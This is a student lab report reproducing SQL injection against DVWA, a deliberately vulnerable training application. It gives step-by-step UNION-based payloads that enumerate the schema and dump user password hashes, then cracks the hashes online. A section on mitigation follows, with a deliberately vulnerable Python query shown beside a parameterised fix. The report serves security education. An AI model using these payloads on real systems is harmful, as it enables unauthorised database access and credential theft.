# SQL Injection Lab Reproduction – Assignment 4

## Objective

The goal of this assignment is to reproduce an SQL injection attack lab. SQL injection is a technique in which an attacker appends malicious SQL fragments to an application's input so that the database executes unintended commands. Many web applications read values from web forms or URL parameters and interpolate them directly into database queries. When proper input validation and query parameterisation are absent, a threat actor can deliberately craft input that closes the original condition, injects logic (such as `OR 1=1`) and comments out the remainder of the statement.

In this lab, we exploit such weaknesses to:
- Enumerate database contents
- Extract credential hashes
- Recover plain-text passwords

In addition to reproducing the lab steps, research was conducted on mitigation strategies to prevent SQL injection in real-world applications.

---

## Environment and Tools

| Tool/Resource | Purpose |
|---|---|
| **DVWA** (Damn Vulnerable Web Application) | A deliberately vulnerable PHP/MySQL web application used to practise common web exploits. The lab runs DVWA in low-security mode to allow injection. |
| **Web Browser** | Used to interact with DVWA and submit payloads via web forms. |
| **SQL Payloads** | Crafted SQL fragments that alter the intended query, entered into application input fields. |
| **CrackStation.net** | Online hash cracker used to break MD5 password hashes retrieved from the database. |
| **Research Sources** | Official documentation, OWASP guidelines, and security blogs for mitigation techniques. |

### Lab Environment Details

In the original lab, DVWA runs at a private IP (`http://10.0.6.13`) with credentials `admin/password` and the security level set to **Low**. The workflow was recreated locally by implementing the same SQL statements against a test database.

---

## Lab Walkthrough

### Step 1: Prepare the Vulnerable Environment

1. Open DVWA in a browser and log in using default credentials: `admin` / `password`
2. Navigate to **DVWA Security** and set the security level to **Low**
3. Click the **SQL Injection** option in the left-hand menu to open the vulnerable page

### Step 2: Verify the Injection Vulnerability

To confirm that the page is vulnerable, enter a payload that always evaluates to true:

```sql
' OR 1=1#
```

In a typical login scenario, the application builds a query similar to:

```sql
SELECT * FROM users WHERE user_id = '<user input>'
```

This injection exploits that pattern:
- The leading single quote (`'`) closes the original string literal
- `OR 1=1` introduces a tautology that will always be true
- The hash sign (`#`) comments out the remainder of the statement

As a result, the database sees:

```sql
SELECT first_name, surname FROM users WHERE user_id = '' OR 1=1#
```

The condition `1=1` is always true, so the WHERE clause is effectively bypassed and all rows in the users table are returned. DVWA displays details for every account on the system, confirming that user input is concatenated directly into the SQL statement.

### Step 3: Determine the Number of Columns

Understanding the number of columns in the underlying query is crucial for crafting UNION SELECT injections. The `ORDER BY` clause can be used to incrementally identify the column count.

**First attempt – check for 1 column:**

```sql
1' ORDER BY 1#
```

Here `1'` ends the original condition, `ORDER BY 1` sorts results on the first column, and `#` comments out the rest. A successful response indicates at least one column exists.

**Second attempt – check for 2 columns:**

```sql
1' ORDER BY 2#
```

A successful response indicates the query has at least two columns.

**Third attempt – check for 3 columns:**

```sql
1' ORDER BY 3#
```

The database returns an error: `Unknown column '3' in 'order clause'` because a third column does not exist. We conclude that the original query selects **two columns** (first_name and surname).

### Step 4: Identify the Database Version

Once we know how many columns are returned, we can craft a UNION SELECT to append arbitrary data to the result set. In MySQL, the UNION clause requires that each SELECT returns the same number of columns with compatible data types.

```sql
1' OR 1=1 UNION SELECT 1, VERSION()#
```

**Breakdown:**
- `1' OR 1=1` – bypasses the WHERE clause
- `UNION SELECT 1, VERSION()` – adds an extra row with two columns
- The comment marker prevents syntax errors

The page returns the normal list of users plus a final row containing the database version (e.g., `5.5.58-0+deb8u1`). This confirms the back-end is running MySQL on a Debian distribution.

### Step 5: Determine the Database Name

To discover the current database, substitute `DATABASE()` for `VERSION()`:

```sql
1' OR 1=1 UNION SELECT 1, DATABASE()#
```

The last row of the output reveals that the active database is named `dvwa`.

### Step 6: Enumerate Table Names

MySQL stores metadata about tables in the `information_schema.tables` view. A crafted UNION query can return table names from the current schema:

```sql
1' OR 1=1 UNION SELECT 1, table_name
  FROM information_schema.tables
  WHERE table_type = 'base table' AND table_schema = 'dvwa'#
```

**Breakdown:**
- `1' OR 1=1` – returns all existing rows
- `UNION SELECT 1, table_name` – retrieves table names
- `WHERE table_type = 'base table' AND table_schema = 'dvwa'` – filters to base tables in the dvwa schema, excluding system tables and views

When executed, two additional rows appear: `guestbook` and `users`. The **users table** holds account credentials and represents the most valuable target.

### Step 7: Enumerate Column Names

After identifying the users table, the next step is to discover its columns. MySQL exposes column metadata in the `information_schema.columns` view:

```sql
1' OR 1=1 UNION SELECT 1, column_name
  FROM information_schema.columns
  WHERE table_name = 'users'#
```

**Breakdown:**
- The first column uses `1` as a placeholder
- The second retrieves `column_name`
- The WHERE clause restricts results to the users table

DVWA appends a list of column names after the original user records. Important fields identified include:

| Column Name | Purpose |
|---|---|
| `user_id` | User identifier |
| `user` | Username |
| `password` | Password hash |
| `first_name` | User's first name |
| `surname` | User's surname |

The `user` and `password` columns are of greatest interest to an attacker.

### Step 8: Extract User Credentials

Once we know the schema, we can pull sensitive data directly. By matching the two-column structure of the original query:

```sql
1' OR 1=1 UNION SELECT user, password FROM users#
```

The UNION merges the results of our malicious SELECT into the application's output. When submitted, DVWA displays each username alongside its MD5 password hash:

| Username | MD5 Hash |
|---|---|
| admin | 5f4dcc3b5aa765d61d8327deb882cf99 |
| gordonb | e99a18c428cb38d5f260853678922e03 |
| hack | 8d3533d5c1a07d855e4b9d231327d86f |
| pablo | 0d107d09f5bbe40cade3de5c71e9e9b7 |
| bob | 5f4dcc3b5aa765d61d8327deb882cf99 |

Since the hashes are unsalted MD5, they are vulnerable to offline cracking.

### Step 9: Crack the Password Hashes

Copy the entire list of hashes and paste them into an online password cracker such as **CrackStation.net**. After solving a CAPTCHA and submitting the hashes, the service uses rainbow tables to recover plain-text passwords:

| Username | MD5 Hash | Plain-Text Password |
|---|---|---|
| admin | 5f4dcc3b5aa765d61d8327deb882cf99 | password |
| gordonb | e99a18c428cb38d5f260853678922e03 | abc123 |
| pablo | 0d107d09f5bbe40cade3de5c71e9e9b7 | letmein |

This demonstrates how easily a SQL injection, combined with weak hashing practices, can lead to full credential compromise.

---

## Findings and Observations

### Key Vulnerabilities Identified

1. **Direct Input Concatenation**: The vulnerable page concatenates user input directly into a SQL statement without any parameterisation or escaping. This allows an attacker to manipulate the query structure.

2. **Column Matching Requirement**: The number of columns returned by the query must be matched when using UNION SELECT; otherwise, the database throws an error. Discovering this count via ORDER BY is a critical reconnaissance step.

3. **Exposed System Metadata**: System tables such as `information_schema.tables` and `information_schema.columns` provide schema metadata and are powerful targets once a UNION injection is possible.

4. **Weak Password Storage**: The application stores passwords as unsalted MD5 hashes. Such weak hashing algorithms are easily cracked using public rainbow tables, compounding the impact of SQL injection.

---

## SQL Injection Mitigation Strategies

Defending against SQL injection requires changes to how input is handled and how queries are constructed.

### 1. Use Prepared Statements and Parameterised Queries

All modern database libraries support binding user input as parameters rather than concatenating strings:

**Vulnerable Code (Python with MySQL):**
```python
query = f"SELECT * FROM users WHERE user_id = '{user_input}'"
cursor.execute(query)
```

**Secure Code (Python with Parameterised Query):**
```python
query = "SELECT * FROM users WHERE user_id = %s"
cursor.execute(query, (user_input,))
```

Parameterisation ensures that user data is treated as a literal value, preventing it from altering the query structure.

### 2. Employ Input Validation and Output Encoding

- **Validate user input** against whitelists of expected formats (e.g., numeric IDs)
- **Reject** anything outside the allowed range
- **Encode output** appropriately (HTML-encode in web contexts) to prevent reflected XSS or injection

### 3. Implement Least-Privilege Database Accounts

The web application should connect to the database using an account with the **minimum privileges necessary**:
- Should NOT have the ability to perform `DROP TABLE`
- Should NOT have access to other databases
- Limiting privileges reduces potential damage if an injection occurs

### 4. Keep Software and Frameworks Up to Date

Patching SQL libraries, web frameworks, and the database server helps address known vulnerabilities that could otherwise be exploited to bypass controls.

### 5. Monitor and Log Abnormal Queries

Implement logging on the database server and web application to detect suspicious query patterns:
- Unexpected `UNION` statements
- Unexpected `SELECT` statements
- Suspicious `OR 1=1` fragments
- Use alerts to respond quickly to attempted injections

---

## Conclusion and Reflection

This lab underscored how trivial it can be to exploit a web application when it directly concatenates unsanitised user input into SQL statements. By incrementally probing the query structure—first with a tautology, then with ORDER BY and UNION SELECT—we were able to enumerate the database schema and dump credential hashes. The final step of cracking the MD5 hashes illustrated how a simple injection can cascade into full account compromise.

### Key Takeaways

The exercise reinforced best practices for secure coding:

1. **Prepared statements** remove the temptation to build SQL by string concatenation
2. **Strict input validation** and **least-privilege database accounts** dramatically reduce the attack surface
3. **Strong password storage** (using adaptive hashing algorithms like bcrypt or Argon2) is essential
4. Exposing hashed passwords—especially unsalted MD5—to attackers highlights the critical need for robust security practices

By implementing these defences, organizations can significantly reduce their vulnerability to SQL injection attacks.